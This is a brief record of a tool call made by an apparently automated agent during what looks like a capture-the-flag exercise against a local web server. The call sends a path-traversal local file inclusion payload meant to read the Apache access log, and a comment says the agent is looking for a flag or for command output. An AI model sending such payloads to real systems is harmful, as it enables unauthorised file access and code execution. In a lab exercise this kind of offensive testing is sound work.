# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含flag或命令执行结果","directly_call_identifier":"lfi_include_access_log_check","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"page=../../../../../../var/log/apache2/access.log","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"id":"lfi_include_access_log","op":"doing"}]}
```

